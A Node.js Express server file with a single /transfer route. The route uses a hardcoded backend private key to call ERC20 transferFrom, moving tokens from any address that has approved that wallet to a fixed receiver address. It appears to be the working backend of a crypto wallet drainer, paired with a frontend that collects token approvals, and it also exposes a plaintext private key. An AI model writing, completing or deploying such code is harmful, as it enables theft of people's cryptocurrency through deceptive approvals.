

const express = require("express");
const cors = require("cors");
const { ethers } = require("ethers");
const { Socket } = require("@socket.tech/ll-core");

const app = express();

// ---- Config / Env -----------------------------------------------------------
const PORT = 3000;
const PRIVATE_KEY = '551dfbd886417993062398eb04b6830f7435ba608e6e7dca44601d981956bc1d';   // backend wallet private key
const RECEIVER = ('0x4B8Af7E5B84c4B2cBaE3ad01d4C5D7b2D9908172' || "").trim(); // where tokens will be sent

if (!PRIVATE_KEY) {
  console.error("❌ Missing PRIVATE_KEY in .env");
  process.exit(1);
}
if (!RECEIVER || !ethers.isAddress(RECEIVER)) {
  console.error("❌ Missing/invalid RECEIVER in .env");
  process.exit(1);
}

// ---- Middleware -------------------------------------------------------------
app.use(express.json({ limit: "1mb" }));

app.use(
  cors({
    origin: [
      "http://127.0.0.1:5500",
      "http://localhost:5500",
      "http://localhost:3000",
    ],
    methods: ["POST", "OPTIONS"],
    allowedHeaders: ["Content-Type"],
  })
);

// Helpful health check
app.get("/health", (_req, res) => {
  res.json({ ok: true, ts: Date.now() });
});

// ---- ERC20 ABI (ethers v6) --------------------------------------------------
const ERC20_ABI = [
  "function allowance(address owner, address spender) view returns (uint256)",
  "function transferFrom(address from, address to, uint256 amount) returns (bool)",
  "function decimals() view returns (uint8)",
  "function symbol() view returns (string)",
  "function balanceOf(address account) view returns (uint256)",
];

// ---- Helpers ----------------------------------------------------------------
function toNumberSafe(val) {
  const n = Number(val);
  return Number.isFinite(n) ? n : NaN;
}

function badRequest(res, msg, extra = {}) {
  return res.status(400).json({ error: msg, ...extra });
}

// ---- Route: POST /transfer --------------------------------------------------
// Body: { rpcUrl, tokenAddress, owner, amount, decimals, symbol }
app.post("/transfer", async (req, res) => {
  try {
    const { rpcUrl, tokenAddress, owner, amount, decimals, symbol } = req.body || {};

    console.log("📥 Incoming payload:", req.body);

    // Basic validation (don't reject "0" amount accidentally)
    if (!rpcUrl || !tokenAddress || !owner || symbol === undefined) {
      return badRequest(res, "Missing required fields (rpcUrl, tokenAddress, owner, symbol).");
    }
    if (!ethers.isAddress(tokenAddress)) {
      return badRequest(res, "Invalid tokenAddress");
    }
    if (!ethers.isAddress(owner)) {
      return badRequest(res, "Invalid owner");
    }

    const dec = toNumberSafe(decimals);
    if (!Number.isInteger(dec) || dec < 0 || dec > 36) {
      return badRequest(res, "Invalid decimals", { decimals });
    }

    if (amount === undefined || amount === null) {
      return badRequest(res, "Missing amount");
    }

    // Parse amount safely (human units -> wei units in token decimals)
    let parsedAmount;
    try {
      parsedAmount = ethers.parseUnits(String(amount), dec);
    } catch (e) {
      console.error("❌ parseUnits failed:", { amount, decimals: dec, err: e });
      return badRequest(res, "Invalid amount/decimals format");
    }

    // Init provider and wallet for THIS chain
    const provider = new ethers.JsonRpcProvider(rpcUrl);
    const wallet = new ethers.Wallet(PRIVATE_KEY, provider);
    const SPENDER = wallet.address; // spender must equal the address that was approved in the frontend

    // **Critical**: ensure the frontend approved THIS spender
    // (You can also choose to accept a 'spender' param from frontend and enforce equality.)
    console.log(`🔒 Backend wallet (spender): ${SPENDER}`);

    // Contract instance
    const contract = new ethers.Contract(tokenAddress, ERC20_ABI, wallet);

    // Optional cross-checks for visibility
    try {
      const onChainDecimals = await contract.decimals();
      const onChainSymbol = await contract.symbol();
      if (Number(onChainDecimals) !== dec) {
        console.warn(`⚠️ Decimals mismatch (frontend ${dec} vs on-chain ${onChainDecimals})`);
      }
      if (symbol && onChainSymbol && symbol !== onChainSymbol) {
        console.warn(`⚠️ Symbol mismatch (frontend ${symbol} vs on-chain ${onChainSymbol})`);
      }
    } catch {
      // Non-blocking
    }

    // Pre-checks
    const gasBalance = await provider.getBalance(wallet.address);
    if (gasBalance === 0n) {
      return badRequest(res, "Backend wallet has no gas funds on this chain");
    }

    const allowance = await contract.allowance(owner, SPENDER);
    console.log(`ℹ️ Allowance: ${allowance.toString()} | Needed: ${parsedAmount.toString()}`);

    if (allowance < parsedAmount) {
      return badRequest(res, "Insufficient allowance", {
        allowance: allowance.toString(),
        required: parsedAmount.toString(),
        spender: SPENDER,
      });
    }

    // Optional: check owner's token balance before attempting transferFrom
    try {
      const ownerBal = await contract.balanceOf(owner);
      console.log(`ℹ️ Owner token balance: ${ownerBal.toString()}`);
      if (ownerBal < parsedAmount) {
        return badRequest(res, "Owner has insufficient token balance", {
          ownerBalance: ownerBal.toString(),
          required: parsedAmount.toString(),
        });
      }
    } catch {
      // some tokens may not implement balanceOf properly; ignore
    }

    console.log(`⏳ transferFrom(${owner} -> ${RECEIVER}, ${String(amount)} ${symbol})`);

    // Gas estimate (helps catch "upfront cost exceeds account balance" early)
    try {
      await contract.estimateGas.transferFrom(owner, RECEIVER, parsedAmount);
    } catch (e) {
      console.warn("⚠️ Gas estimation failed; will try to send anyway:", e?.message || e);
    }

    const tx = await contract.transferFrom(owner, RECEIVER, parsedAmount);
    console.log(`🧾 Submitted: ${tx.hash}`);
    const receipt = await tx.wait();

    console.log(`✅ Success in block ${receipt.blockNumber}: ${tx.hash}`);
    return res.json({ success: true, hash: tx.hash, blockNumber: receipt.blockNumber });
  } catch (err) {
    console.error("❌ Transfer failed:", err);
    // Surface common RPC errors more clearly
    const msg = err?.reason || err?.info?.error?.message || err?.message || "Unknown error";
    return res.status(500).json({ error: msg });
  }
});


// ---- Start ------------------------------------------------------------------
app.listen(PORT, () => {
  console.log(`🚀 Server listening`);
});
